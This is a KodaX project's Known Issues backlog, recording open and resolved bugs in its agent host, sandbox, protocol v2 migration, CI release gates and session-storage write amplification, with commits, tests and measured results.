# Known Issues

_Last Updated: 2026-12-23_

---

> **Archive Notice**: Historical issue records are maintained in `docs/ISSUES_ARCHIVED.md`.
> This file tracks the active issue backlog plus recently resolved issue records that have not yet been archived.

## Host protocol v2 non-blocking follow-ups after v1 removal (2026-12-10, FEATURE_314 T15)

Migrated from the retired `feature-314-test-classification.md` design record upon closing FEATURE_314:

- Launcher handshake cancellation does not abort in-flight handshakes (`HostRpcClientOptions` has no `signal`), and the window between discovery and `ensureHost` does not re-check the deadline.
- Cancelling `host.preflight` does not cancel an in-flight engine scan (`management.inspect()` does not accept an `AbortSignal`).
- History item IDs and `blobId` values change across Host restarts.
- `skill.list` does not support `userInvocableOnly`.
- `config.json` `autoMode.classifierModel` is not forwarded to the v2 Host Session defaults (Host reads flat Session keys).
- `ensureKodaXHostClient` does not take a `defaultProvider` option and has no public passive "connect-only, never-start" local v2 helper.
- For non-canonical `KODAX_HOME`, daemon files live under `<home>/runtime/daemon` while Run state lives under `<home>/.kodax/runtime/profiles`; home retention inspects `<home>/runtime/profiles` so non-canonical profile state is retained rather than pruned.
- On Windows with very deep `KODAX_HOME` paths, 68-character input-derived Run IDs combined with Workflow worktree paths can exceed Git's path-length limit.

## Artifact SDK acceptance gaps (2026-10-13)

Current source `27d08788` supports unified file evidence; its model-facing
locator schema still advertises fields that the kind-specific SDK decoder rejects.
Some nested source/raster objects and color requirements also lack precise tool
descriptions. Natural-task GLM/DeepSeek smoke observed automatic rendering and
grounded visual findings, but full repair/re-review/delivery has not passed all
checks under the recorded budgets/provider failures. Native Word/WPS fidelity
remains unverified. These are not claims that Space cannot trigger review or
that every CLI lacks tools; the default adapter inspection was local in scope.
See [evidence and remaining work](test-guides/FEATURE_301_v0.7.97_TEST_GUIDE.md#natural-task-observations-2026-10-13)
and [actual SDK support](ARTIFACT_SDK.md). No production fix is claimed by this
documentation update.

## Issue numbering after the 2026-10-02 integration

Published mainline Issues 340–344 keep their identities. Worktree-only Issues
340/341/342/343/344 are now 348/349/350/351/352 respectively; their existing
resolution evidence is retained. Issues 345–347 are unchanged.

Integration note (2026-10-31): worktree-only Goal Issue 370 became Issue 376. Mainline Issue 370 (history wheel navigation) retains its identity.
Integration note (2026-11-02): mainline published its own Issue 376 (Windows gate audit), so the worktree Goal issue is now Issue 377.

## Nested provider observations can duplicate child usage summaries (2026-10-31)

The bounded child-contract eval wraps a real provider in a Relay. Its outer
`provider_operation` and inner `physical_attempt` both report the same usage;
`child-fallback.ts` currently sums distinct request IDs without excluding an
enclosing operation receipt. A zero-network replay yields 110 tokens for a
single native operation and 220 for the nested Relay. The three eval routes
therefore show 156,500 aggregate child tokens for 78,250 raw API tokens and
11 actual requests. No extra paid requests were made.

Ordinary built-in provider calls use a single operation and do not reproduce
this case. Custom nested providers may encounter the same summary boundary.
This predates the child contract projection; the eval uses raw per-call usage,
not the duplicated child summary. It does not establish duplicate Goal charging.
No production accounting change is claimed here. See the
[recorded scope and evidence](test-guides/FEATURE_TOKEN_EFFICIENCY_v0.7.97_TEST_GUIDE.md#最终生产child独立smoke).

## Issue 496: `ask_user_question` options without a `label` string rendered as `[object Object]`

- Priority: Medium
- Status: Resolved
- Introduced: object options of `ask_user_question`; found after `v0.8.0-alpha.1`
- Created: 2026-12-18
- Fixed: `v0.8.0-alpha.2` (`da5cc4ee9`)
- Resolved: 2026-12-18

### Problem

`ask_user_question` read an option's label only from `label` and stringified
an option object without one. A model that wrote `{ title: 'Branch commits',
value: 'branch' }`, `{ text: 'Merge diff' }` or only a `value` with a
`description` produced an option labeled `[object Object]`, and an option
object with no string at all reached the dialog the same way.

### Resolution

An option label falls back through `label`, `title`, `text`, `name`, `value`
and `description`, and an option without any non-empty string is refused with
a tool error that names the option before the dialog opens. Reserved values are
checked after normalization, and a `recommended` option still supplies the
default. Covered by `packages/coding/src/tools/ask-user-question.test.ts`.

## Issue 495: A provider answer cut off at its output limit lost text or ended as complete

- Priority: Medium
- Status: Resolved
- Introduced: the CAP-074 max-tokens continuation and the Runner adapter's continuation ladder; found after `v0.8.0-alpha.1`
- Created: 2026-12-18
- Fixed: `v0.8.0-alpha.2` (`d3c930a7d`)
- Resolved: 2026-12-18

### Problem

A reply that stopped at `max_tokens` or `length` without a tool call lost
text on every path. The Run kept only the last segment of a continued answer,
because each turn replaced the answer text with its own segment. The
continuation ladder of the managed Runner resumed a reply only when it had
produced public text, so a model that spent its whole output budget thinking
failed with "Provider returned no user-visible text or tool calls" instead of
resuming. The usage of a request that a same-turn budget escalation replaced
was never charged to the Run budget. An answer that was still unfinished after
three continuations ended the Run as
`completed`, and the Session view reported one notice code, `output_limit`,
for a continuation in progress and for exhaustion alike.

### Resolution

A truncated reply without a tool call is resumed up to three times within the
Run budget, thinking-only replies included; the reasoning stays in replay
blocks and never enters the answer. The segments of one answer are joined
without a separator, a tool call starts a new answer, and each physical
request is charged once. An answer that stays unfinished ends the Run with
`status: 'interrupted'` and the code `output_limit` and keeps its partial text
as `finalText`; `RunResult.outputLimitReached` and
`KodaXResult.outputLimitReached` mark it for SDK callers. The notices are
`output_limit_continuing` and `output_limit_exhausted`. Covered by
`packages/coding/src/agent.max-tokens.test.ts`,
`packages/coding/src/task-engine/runner-driven.test.ts`,
`packages/coding/src/agent-runtime/__contract-tests__/cap-074-max-tokens-cont.contract.test.ts`,
`packages/host/src/kodax-host.provider-verify.test.ts`,
`packages/host/src/kodax-host.run-budget.test.ts` and
`packages/host/src/runtime-daemon/host-view.test.ts`.

## Issue 494: A trusted text commit that begins while another replaces its target fails to canonicalize the path

- Priority: Low
- Status: Open
- Introduced: the trusted text transaction host; met by Release dispatch `49997979228`
- Created: 2026-12-17

### Problem

`commit` and `snapshot` canonicalize the target before they reach the native
transaction, with an `lstat` followed by a `realpath`. When a second Runtime
commits the same target while the first is replacing it, the file can be
absent between those two calls, and the second one fails with `Unable to
canonicalize Runtime filesystem policy root` instead of reporting `stale`.
The failure is closed: the second Runtime writes nothing. It was seen once,
in the `packaged Electron daemon (Windows)` job of Release dispatch
`49997979228`, and not in five runs of the step on a development machine.

The case now demands exactly one writer and accepts that the loser reports
`stale` or fails on that path (`ddec1edb3`). The product behavior is
unchanged in this pre-release.

### Next Step

Decide whether a target that vanishes between `lstat` and `realpath` is a
missing path or a `stale` revision, rather than a policy error.

## Issue 493: A search whose root path check fails reports `No matches` with no marker

- Priority: Low
- Status: Open
- Introduced: the readable-path guard's fail-closed root check; met by one trial of the stress case in Release dispatch `49980247163`
- Created: 2026-12-17

### Problem

`glob`, `grep` and `code` ask the readable-path guard before they descend
into the root. When the check answers false the search ends with an empty
page and the tool reports `No matches for "<pattern>"` without a
`[SOURCE_INCOMPLETE: …]` marker. The guard answers false for a policy
denial and also when `realpath` or `lstat` of the root fails with an error
other than `ENOENT`, so one transient filesystem error under load turns a
search into an empty answer that reads as complete.

In the `packaged Electron daemon (Windows)` job of Release dispatch
`49980247163` one trial of the multi-session stress case reported
`completed` after `run.stop`. A Run ends that way only when its five
searches answered without an error before the stop took effect, while a
search on that fixture otherwise runs about 30 s and ends with a tool
timeout. The case now accepts a Run whose five searches answered before
the stop and prints their answers (`895179260`). The answers of that trial
were not recorded, so the root check is a candidate cause and not a
confirmed one; more than 480 trials on a development machine did not
repeat the outcome.

### Next Step

Read the `early` answers in the metrics line of the stress case the next
time a Run ends before its stop. If they are `No matches` with no marker,
decide whether a failed root check should say so instead.

## Issue 492: The macOS setup guide still sends Intel Mac users to `brew install ripgrep`

- Priority: Medium
- Status: Open
- Introduced: Homebrew's September 2026 end of Intel macOS bottles; found while fixing Issue 491
- Created: 2026-12-17

### Problem

`getKodaXSandboxSetupGuidance`, the REPL setup guide, the manual topic on
the shell sandbox and `public_docs/configuration/sandbox.md` name
`brew install ripgrep` as the macOS sandbox dependency. On an Intel Mac that
command now builds `ripgrep` and its build dependencies from source, as it
did on the CI runner in Issue 491; Apple Silicon still pours a bottle.

### Next Step

Decide the supported Intel macOS path and name it wherever the dependency is
listed. The CI runner takes the official `ripgrep` release.

## Issue 491: The darwin-x64 jobs could not install ripgrep after Homebrew ended Intel macOS bottles

- Priority: High
- Status: Resolved
- Introduced: Homebrew's September 2026 end of Intel macOS bottles; first met by Release dispatch `49971247438`
- Created: 2026-12-17
- Fixed: `v0.8.0-alpha.1` (`817337633`)
- Resolved: 2026-12-17

### Original Problem

Both `darwin-x64` jobs (`build` and `trusted text and POSIX sandbox`) install
the macOS sandbox dependencies with `brew install ripgrep socat` on
`macos-15-intel`. Homebrew no longer builds bottles for Intel macOS. On the
`20261207.0896` image the command resolves 21 formulae to build from source,
LLVM, Rust and Python among them, and the downloads from `ftp.gnu.org` time
out. The build failed in that step after 22 minutes and the trusted text job
was cancelled at the job's 30 minute limit. The last green `darwin-x64` build
(`48262982114`, 2026-12-09) poured the `ripgrep--15.2.0` and
`socat--1.8.1.3` bottles.

### Resolution (2026-12-17)

Intel runners take `ripgrep` 16.0.0 from the official release, checked
against a SHA-256 pinned beside it, and install it to `/usr/local/bin`. The
official archive holds one x86_64 Mach-O that carries no
minimum-system-version load command. Apple Silicon keeps Homebrew. `socat`
is not installed on Intel: it backs the Linux sandbox only, and no macOS
step calls it. `tests/release-workflow.test.ts` keeps the two workflow copies
identical and the pin in place. The Intel branch ran on the release
workstation with stand-ins for `uname`, `sudo`, `brew` and `rg` (real
download, checksum and extraction; a wrong checksum fails the step). Both
`darwin-x64` jobs then passed the step and their jobs in Release dispatch
`49980247163`.

## Issue 490: The packaged Electron daemon gate still called the retired protocol v1 shapes

- Priority: High
- Status: Resolved
- Introduced: the v2 client migration of the gate (`e71203f95`, FEATURE_314)
- Created: 2026-12-17
- Fixed: `v0.8.0-alpha.1` (`8f6946649`)
- Resolved: 2026-12-17

### Original Problem

`tests/fixtures/electron-daemon-smoke/main.cjs` and
`scripts/test-electron-daemon-smoke.mjs` moved to `ensureKodaXHostClient`
on 2026-12-16, and the step has not run since: every candidate Release
dispatch stopped at an earlier gate. Five calls kept the shape of the
retired v1 client, and the Host refuses each one:

- `session.create` sent a `sessionId`; v2 returns the Session it created.
- The settings patch sent `autoModeEngine`, which no longer exists.
- `stats.tools` sent a `runId`; the contract lists a Session and names
  the Run on each entry's `target`.
- `run.wait` asked for 300 s; the contract bounds one wait at 60 s.
- `host.preflight` returns the list of connected clients, where the gate
  compared a count.

### Resolution (2026-12-17)

The fixture uses the returned Session, selects its Run's entries by
`target.runId`, waits in 60 s rounds inside the former 300 s budget and
counts the listed clients; a failed Run reports its outcome `code` and
`message`. The unit tier now drives the fixture's query loop and the
gate's client count against `host-protocol.contract.json`
(`electron-daemon-smoke-fixture.test.ts`,
`electron-daemon-smoke-artifacts.test.ts`), so an undeclared parameter
key, an out-of-range number, another Run's observation and a listed
client array each fail before CI. The fixed gate also passed on the
release workstation under plain Node in place of Electron: real Host
cold start, real Windows restricted-user sandbox, 20 queries, console
probe, attach and detach, stop and restart. The Electron packaging and
Node-mode probes stay with Full CI.

## Issue 489: A `--git-dir` target with backslashes was not resolved on Windows

- Priority: Low
- Status: Resolved
- Introduced: the git read-safety check (first affected version not identified)
- Created: 2026-12-16
- Fixed: `v0.8.0-alpha.1` (`9db5a5b6b`)
- Resolved: 2026-12-16

### Original Problem

`resolveStaticDir` passed a static `--git-dir` or `--work-tree` target to
`resolveExecutionPath` as written. On Windows a command such as
`git --git-dir=C:\repo\.git status` uses backslashes, and the target did not
resolve, so the read-only check could not inspect that repository's config.

### Resolution (2026-12-16)

`resolveStaticDir` replaces backslashes with forward slashes on `win32`
before resolving the target. An unsafe repository is refused and a clean one
runs as a read, as with a forward-slash target
(`permissions/permission.test.ts`, "inspects target repository referenced via
git -C and --git-dir").

## Issue 488: A queued input with a private lease skipped the Session policy recheck at delivery

- Priority: High
- Status: Resolved
- Introduced: `FEATURE_344` conditional admission with private leases (unreleased)
- Created: 2026-12-16
- Fixed: `v0.8.0-alpha.1` (`47902bfb5`, `d9deef7fe`)
- Resolved: 2026-12-16

### Original Problem

An `after_turn` or ordinary queued input is checked against the Session policy
when it is admitted and again when the Host delivers it to the next Run.
Inputs that carried a private credential or tool lease took the lease path and
skipped the second check. A policy tightened while the input waited, a default
Skill that became unavailable, or a lease that was revoked or replaced did not
block the input.

### Resolution (2026-12-16)

Delivery now checks each queued input against one Session policy snapshot and
rechecks private leases after asynchronous Skill preparation. A resumed
registration continues, and a replacement lease cannot join an older Run. A
blocked input stays readable through `input.get` and can be withdrawn.
Regressions: `kodax-host.skill-submit.test.ts`,
`kodax-host.skill-exact-acceptance.test.ts`, `kodax-host.rolling-images.test.ts`,
`runtime-daemon/host-rpc.test.ts`, `host-protocol/host-client.test.ts` and
`task-engine/root-failure-contract.test.ts`. Contract:
[CLIENT_CONTRACT.md](CLIENT_CONTRACT.md) and
[host-protocol-spec.md](../public_docs/sdk/host-protocol-spec.md).

## Issue 487: The Script cell deadline counted worker startup

- Priority: Medium
- Status: Resolved
- Introduced: the Script cell deadline (first affected version not identified)
- Created: 2026-12-16
- Fixed: `v0.8.0-alpha.1` (`c476519d2`)
- Resolved: 2026-12-16

### Original Problem

ADR-109 defines the cell deadline as guest execution time. The host deadline
started when the cell began, so the Worker thread, the tsx loader and the
QuickJS initialization were charged against `timeoutMs`. On a loaded machine a
cell with a short `timeoutMs` could time out before its first guest statement
ran.

### Resolution (2026-12-16)

The deadline pauses until the worker posts `ready`, which it does after
bootstrap and QuickJS initialization and before guest execution. Bootstrap
keeps its own bound of `max(timeoutMs, 15 s)`, so a hung worker still fails
closed. Covered in `agent-runtime/script/cell.test.ts` (ADR-109, amended
2026-12-16).

## Issue 486: A Run was published before its admission was durable

- Priority: Medium
- Status: Resolved
- Introduced: Host protocol v2 run admission (first affected version not identified)
- Created: 2026-12-16
- Fixed: `v0.8.0-alpha.1` (`c476519d2`, `b27940968`)
- Resolved: 2026-12-16

### Original Problem

Admission added a Run to the Host's run table before the Run was queued or
launched, and marked a product batch as submitted at the same point. A client
could read a Run whose admission had not completed. If the queue or launch
step then failed, the table held a Run that had never been admitted, and a
batch could name such a Run. Found in review while stabilizing the release
gates; no failure was traced to it.

### Resolution (2026-12-16)

The Run table entry is written by the queue and the launcher, after the
durable admission and before `run.started` is emitted. A product batch is
marked submitted from that same point, so every published Run ID names a
registered Run (`runtime/run-queue.ts`, `runtime/run-launch.ts`,
`runtime/run-admission.ts`).

## Issue 485: A daemon start reported a pre-v2 Host as an identity mismatch

- Priority: Medium
- Status: Resolved
- Introduced: `FEATURE_314` v2-only launcher (unreleased)
- Created: 2026-12-16
- Fixed: `v0.8.0-alpha.1` (`c476519d2`)
- Resolved: 2026-12-16

### Original Problem

The launcher refused a Host from before protocol v2 with `host_too_old`. A
daemon start that found the same Host holding the home did not: the health
observation reported the failed v2 handshake as an unreachable endpoint, and
the start failed with `identity_mismatch` or `host_unhealthy`, which a client
may retry.

### Resolution (2026-12-16)

A live endpoint that answers the v2 handshake in an incompatible protocol is
recorded as `protocolMismatch`. The start then fails with the non-retryable
`host_too_old` and names the Host's version, and the launcher reports that
reason unchanged. The Host is never stopped. Regressions:
`runtime-daemon/lifecycle.test.ts`, `runtime-daemon/process.test.ts`,
`host-launcher.test.ts`.

## Issue 484: A sandboxed command could write note memory

- Priority: High
- Status: Resolved
- Introduced: `b8e16314f` (FEATURE_308 note stores; never masked by the shell sandbox)
- Created: 2026-12-17
- Fixed: `v0.8.0-alpha.1` (`d639be3d7`)
- Resolved: 2026-12-17

### Original Problem

HLD §10 makes the notes directories governed paths that shell commands may
read but not write. The shell sandbox policy put `memory-scopes/` and each
legacy `projects/<key>/memory/` in its deny-write roots, and nothing else. A
command could write `notes/` and any `projects/<key>/notes/` whenever the
KodaX home lay inside a writable folder, for example with KodaX started in the
home folder. Found by the Windows note memory OS boundary gate while preparing
the release (`Memory write escaped OS mask`, run
[49759699846](https://github.com/icetomoyo/KodaX/actions/runs/49759699846)).

### Resolution (2026-12-17)

Both note stores are deny-write roots on every platform. Each project store is
enumerated with the legacy memory directory when a write root overlaps
`projects/`, and `notes/` joins the internal Agent Home directories. The gate
now probes both note stores: on a real Windows sandbox it fails without the
fix, with either store unmasked, and passes with it. Unit coverage:
`sandbox-runtime.test.ts`, "keeps Memory readable while masking writes under a
%s workspace grant". The local reproduction needs a workspace TEMP inside the
profile but outside `AppData`; see
[release.md](release.md#current-release-execution).

## Issue 483: Host Session turns still trigger redundant full-file rewrites and large cache manifest writes

- Priority: High
- Status: Resolved
- Introduced: `b13efc9d3` (Stage 1 linear snapshot append; exposed by end-to-end Host write audit)
- Created: 2026-12-14
- Fixed: `v0.8.0-alpha.1` (`378487857`)
- Resolved: 2026-12-16

### Original Problem

After Stage 1 (`b13efc9d3`) reduced standalone `FileSessionStorage.save()` write amplification by 90.4%, end-to-end `createKodaXHost` write audits on a ~1.00 MiB Session showed 15.96 MiB written for a single 12-tool turn and 24.74 MiB written for three 4-tool turns (only ~0.08 MiB of new message/cache payload):

1. **Duplicate no-op saves** (`runner-driven.ts:2073` and `runner-driven.ts:2826`) save zero new messages, bypass `prepareSnapshotAppend` (`next.entries.length <= before.entries.length`), and trigger 2 full 1 MiB `main.jsonl` rewrites per turn.
2. **User input admission** (`run-admission.ts:640`) passes an explicit pre-lock `lineage`, bypassing `!data.lineage` in `storage.ts:1936`, triggering 1 full 1 MiB `main.jsonl` rewrite and 1 full 1 MiB `cache:data` rebuild per turn.
3. **Large `conversation-cache.json` manifest** (~207 KiB per append from the 128 KiB base64 Bloom filter plus 0–85.3 KiB `sourceRevisionState.files[].tail`) accounts for 33.7%–40.6% of total bytes written.
4. **UI checkpoints & pre-save reads**: mid-run `mutateUiHistory(append=true)` sets `hasUiHistoryUpdate` and breaks the append chain on the next save; turn-end `mutateUiHistory(append=false)` forces a full rewrite; `session-snapshot.ts:318` re-reads `main.jsonl` right before `storage.save()` reads it again under lock (90–137 MiB read).

Expected: Phased elimination starting with Batch 1 (no-op snapshot short-circuit in `mergeAndWriteInternal` + linear append on `run-admission`), followed by manifest compression (Batch 2), read-amplification reduction (Batch 3), and UI/Actor/fsync follow-ups.

Design & phased plan: retired to Git history (`docs/designs/session-write-amplification-stage2-2026-12-14.md`); final architectural invariant and persistence contract live in [DD.md](DD.md#startup-and-resume-projections-2026-10-15-source).

#### Progress (2026-12-14 — Batch 1 Landed in `91e5095ee`)

- **P0.1 (`packages/host/src/session/storage.ts`)**: Added `hasSameSnapshotMetadata()`, `canSkipUnchangedSnapshot()`, and `refreshCellStartedCheckpoint()` in `mergeAndWriteInternal` to short-circuit unchanged canonical snapshots while preserving all safety guards (torn EOF / missing `mainIdentity`, missing `lineageIdentityFilterHash`, pending `hasUiHistoryUpdate`, draft promotion, metadata/errorMetadata changes, archive transitions) and keeping valid `prepareSessionAppend` baselines intact.
- **P0.2 (`packages/host/src/session/storage.ts`, `packages/host/src/runtime/run-admission.ts`)**: Added locked `FileSessionStorage.appendInputMessage()` (reusing its locked read via `preloadedExisting`) and switched `startRun()` user-input persistence to it. Checks `inputId` and appends only the new user message against the latest locked active path, preserving linear append (zero `main.jsonl` rewrite and zero `cache:data` rebuild) while preventing concurrent `rewind()` history resurrection and concurrent same-content different-`inputId` drops.
- **Verification**: Host `tsc -b` + root `tsc --noEmit` clean; 8-file regression suite **216 passed / 3 skipped / 0 failed**. Real-Host ~1 MiB A/B audit: Scenario A 15.96 → 9.17 MiB (-42.5%); Scenario B 24.74 → 10.38 MiB (-58.0%, full rewrites 12 → 3, cache `.data` rebuilds 3 → 0).

#### Progress (2026-12-15 — Batch 2 Landed)

- **P0.3 (`packages/host/src/session/source-revision.ts`, `packages/host/src/session/conversation-page-cache.ts`)**: Bumped `CACHE_VERSION` to `12` and added lossless `deflateRawSync(level: 1)` encoding (`deflate:` prefix when strictly smaller than uncompressed base64) for persisted `identityFilter` and `sourceRevisionState.files[].tail` inside `.conversation-cache.json`, reusing `SOURCE_CHUNK_BYTES` and `MAX_SOURCE_REVISION_FILES` (rejecting `files.length === 0 || > 3` before inflating), strict `inflateRawSync(..., { maxOutputLength })` caps (`128 KiB` filter / `SOURCE_CHUNK_BYTES - 1` tail), narrowed zlib/`ERR_BUFFER_TOO_LARGE` error handling, and unchanged canonical in-memory types & identity-filter SHA-256 semantics.
- **Verification**: Host `tsc -b` + root `tsc --noEmit` clean; `conversation-page-cache.test.ts` (**33 passed**) and `storage.test.ts` (**141 passed**) plus prior 9-file regression suite (0 failed). Real-Host ~1 MiB A/B audit: Scenario A `9.17 → 3.50 MiB` (-78.1% vs baseline; manifest writes `5.83 → 0.16 MiB`); Scenario B `10.38 → 3.82 MiB` (-84.6% vs baseline; manifest writes `6.78 → 0.23 MiB`, manifest reads `6.80 → 0.23 MiB`).
- **Batch 1 Durability Fix (`432198cc4`, `packages/host/src/session/storage.ts`, `packages/host/src/session/storage-append.test.ts`)**: Tracked per-instance `syncedMainIdentities` (recorded only after `writeSessionInternal` or `syncExistingSessionFile`, cleared before unsynced `appendSessionRecords` / `appendPreparedSessionTail` / `appendUiHistoryDelta` and on delete/cleanup) so `canSkipUnchangedSnapshot()` calls `syncExistingSessionFile()` (`lstat` regular single-link guard + `open('r+')` + identity verification + `handle.sync()`) whenever the current file identity has not been durably synced by this instance (script receipts, prepared tails, cold instances), propagating sync failures cleanly while keeping hot-path same-instance no-ops at 0 rewrites and 0 redundant `fsync`s. Verified with Host `tsc -b`, root `tsc --noEmit`, 8-file regression suite (**244 passed / 3 skipped / 0 failed**), and real-Host E2E audit (`3.50 MiB` / zero extra hot-path fsyncs).

#### Progress (2026-12-15 — Batch 3 Landed)

- **P1.1 (`packages/agent/src/types.ts`, `packages/coding/src/agent-runtime/middleware/session-snapshot.ts`, `packages/host/src/session/storage.ts`)**: Added optional `KodaXSessionStorage.saveHostOwnedSnapshot(id, data): Promise<boolean>` and implemented it on `FileSessionStorage` so Host-owned snapshot saves preserve `title` (when non-empty), `gitRoot`, `runtimeInfo`, draft promotion, and atomic non-recreation of removed Sessions under a single locked `readSession()` (removing the pre-save `storage.load()` duplicate read & unlocked `syncAppendState` overwrite while keeping full fallback for custom/mock storages). Also threaded `preloadedExisting` through `mutateUiHistory` (when read from disk), `appendSessionRecords` fallback, `mutateRuntimeInfo`, `mutateTitle`, `promoteOwned`, and `appendSessionDelta` to eliminate intra-lock duplicate `readSession()` calls.
- **Verification**: `@kodax-ai/agent` + `@kodax-ai/coding` + `@kodax-ai/host` `tsc -b` & root `tsc --noEmit` clean; 10-file cross-package regression suite **380 passed / 3 skipped / 0 failed**. Real-Host ~1 MiB A/B audit: Scenario A `main.jsonl` reads `87.13 → 57.43 MiB` (-34.1%, 85 → 56 ops); Scenario B `main.jsonl` reads `~126 → 89.14 MiB` (-29.3%, 119 → 83 ops) and total writes `3.82 → 2.81 MiB` (-88.6% vs baseline); Shutdown writes `2.22 → 1.11 MiB` (-50.0%), reads `5.50 → 3.30 MiB` (-40.0%), fsyncs `2 → 1`.
- **Batch 3.1 Review Hardening (`packages/agent/src/types.ts`, `packages/coding/src/agent-runtime/middleware/session-snapshot.ts`, `packages/host/src/session/storage.ts`, `session-snapshot.test.ts`, `storage-append.test.ts`)**:
  - Extracted `recoverIncompleteToolCallsLocked()` from `load()` and invoked it inside `saveHostOwnedSnapshot()` when `consecutiveErrors > 0` without an active Actor/turn, restoring interrupted tool-call cleanup and Visual Script recovery semantics while keeping the normal path at 1 read.
  - Added `{ preserveAuthoritativeHistory?: boolean }` to `saveHostOwnedSnapshot()` so unsafe Host error snapshots preserve the latest locked authoritative history without a pre-save `load()` TOCTOU window.
  - Hardened `syncExistingSessionFile()` with a post-close `fs.lstat(filePath)` identity check to detect external replacement during no-op `fsync` (`SessionReadError('data_changed')`).
  - Isolated `mutateUiHistory()` callback `session.uiHistory` to the same cloned array as `history`, preventing baseline pollution of no-op/delta checks.
  - Centralized unsynced appends via `appendUnsyncedMainFile()`, converted `mergeAndWriteInternal()` trailing flags to named options, and added `spyMainFileSyncs` / `spyMainFileReads` (tracking both `fs.readFile` and `handle.readFile`).
  - **Verification**: `@kodax-ai/agent` + `@kodax-ai/coding` + `@kodax-ai/host` `tsc -b` & root `tsc --noEmit` clean; 10-file regression suite **384 passed / 3 skipped / 0 failed**.

#### Progress (2026-12-15 — Batch 4 Landed)

- **P1.2 + P1.3 (`packages/host/src/session/resumable-session.ts`, `storage-types.ts`, `lineage-merge.ts`, `resume-discovery.ts`, `storage.ts`, `packages/host/src/runtime/session-views.ts`)**:
  - Added lightweight `presentationOnlyHistoryCount` and cumulative `uiHistoryAppendBytes` fields to `PersistedMetaUpdateLine` across all 4 append producers (`appendUiHistoryDelta`, `appendSnapshot`, `appendPreparedSessionTail`, `appendSessionRecords`), updated `countEffectiveResumableSessionItems()` in both `resume-discovery.ts` and `storage.list()`, and updated `resume-index` in `appendUiHistoryDelta()` whenever `presentationOnlyHistoryCount` changes — eliminating the unfolded UI delta count mismatch across `load()`, `readEffectiveSessionMetadata()`, `storage.list()`, and `listCliResumeSessions()`.
  - Decoupled linear message appends (`prepareSnapshotAppend`) and lineage-less no-op skips (`canSkipUnchangedSnapshot`) from small `uiHistoryTail` deltas while preserving full-rewrite folding for explicit-lineage saves, full `uiHistory` prepared tails, and `uiHistoryAppendBytes > UI_HISTORY_APPEND_LIMIT_BYTES` (1 MiB) persisted across message appends, reloads, and cold instances.
  - Added durable `{ append: true, sync: !hasActiveRun }` turn-end UI checkpoints (`appendSyncedMainFile()` with `writeSnapshotBytes` rollback + post-close `lstat` check, plus `syncExistingSessionFile()` flush when unchanged, and pre-sync/post-sync identity comparison in `syncExistingSessionFile()` to reject in-place appends during no-op `fsync`).
- **Verification**: `@kodax-ai/host` `tsc -b` + root `tsc --noEmit` clean; 15-file regression suite **450 passed / 3 skipped / 0 failed** (including 5 new Batch 4 TDD tests in `storage-append.test.ts` plus `storage.ui-history-append.test.ts` and 4 `session-view*.test.ts` suites). Real-Host ~1 MiB E2E audit: Scenario A total written **15.96 → 0.49 MiB (-96.9%, 0 FULL rewrites, 0 cache rebuilds)**; Scenario B total written **24.74 → 0.65 MiB (-97.4%, 0 FULL rewrites, 0 cache rebuilds)**; Shutdown **1.13 MiB**.
- **Batch 4.1 Review Hardening (`snapshot-tail.ts`, `resumable-session.ts`, `resume-discovery.ts`, `lineage-merge.ts`, `storage.ts`, `storage-append.test.ts`)**:
  - Added deterministic `encodeUiHistoryDeltaLine()` (`{"_type":"meta_update","uiHistorySkip":...}` prefix) and extended `isTornSnapshotLine()` so torn EOF UI delta lines recover at every byte cut under strict `read()` / `readFullSnapshot()` while still rejecting interior or non-UI corruption (`data_corrupt`).
  - Stabilized `uiHistoryAppendBytes` serialization via fixed-point `encodeStabilizedUiHistoryDelta()` and exact disk-line accumulation in `applyMetaUpdateToSnapshot()` (also reducing nesting depth `<= 3`); propagated `latest.uiHistoryAppendBytes` in `load()`'s `consecutiveErrors > 0` branch and enforced the 1 MiB cap in `appendPreparedSessionTail()`.
  - Unified post-sync path verification (`verifySyncedMainFilePath`) across `syncExistingSessionFile()` and `appendSyncedMainFile()`, verified expected post-append file size in `appendSyncedMainFile()` (invalidating `syncedMainIdentities` + `appendState` on mismatch), standardized `Number.isSafeInteger` checks, and extracted `refreshUiDeltaResumeIndex()` so durable turn-end UI checkpoints always keep `resume-index` valid (0 `.jsonl` opens on `listCliResumeSessions()`) even when `presentationOnly` count is unchanged.
  - **Verification**: `@kodax-ai/host` `tsc -b` + root `tsc --noEmit` clean; 15-file regression suite **454 passed / 3 skipped / 0 failed**. Multi-size E2E scaling audit (1 / 10 / 50 MiB) surfaced that `archivedRecords.length === 0` + incomplete Bloom Filter hashing caused compacted 10 MiB / 50 MiB sessions to fall back to FULL rewrites.
- **Batch 4.2 — Compacted Session Incremental Persistence + Batch 4.1 Polish (`packages/host/src/session/lineage-merge.ts`, `storage.ts`, `storage-append.test.ts`)**:
  - **Unified Complete Bloom Filter Invariant (P0)**: In `mergeAndWriteInternal`, full writes now pass the canonical `completeLineage` (`allArchivedRecords` + `archiveResult.slimmedLineage` including newly created `archive_marker` entries) with `conversationLineageIsComplete: true` into `writeSessionInternal` and `rebuildConversationCache` — guaranteeing `main.lineageIdentityFilterHash === hash(manifest.identityFilter)`, rejecting duplicate `archive_marker` IDs in `appendPreparedSessionTail`, and avoiding a redundant `readArchivedEntries()` during cache rebuild.
  - **Compacted-Session No-Op & Linear Append (P1)**: Lifted the blanket `archivedRecords.length === 0` gate in `mergeAndWriteInternal` (keeping `archiveResult.archivedEntries.length === 0`, full `manifest.identityFilter` hash equality, and `boundaryRevision` sidecar checks), so compacted sessions with `.islands.jsonl` now hit no-op & linear append (legacy mismatched sessions heal once on next append).
  - **Batch 4.1 Polish**: Upgraded legacy sessions missing `lineageIdentityFilterHash` via one full save before appending UI deltas; added `staleResumeIndexSessions` so interleaved `mid-run UI delta → no-op save → unchanged turn-end checkpoint` still refreshes `resume-index` (0 `.jsonl` opens); shared `serializeWithExactByteLength()`, converted `refreshUiDeltaResumeIndex()` to named options, and deduplicated `applyMetaUpdateToSnapshot()`.
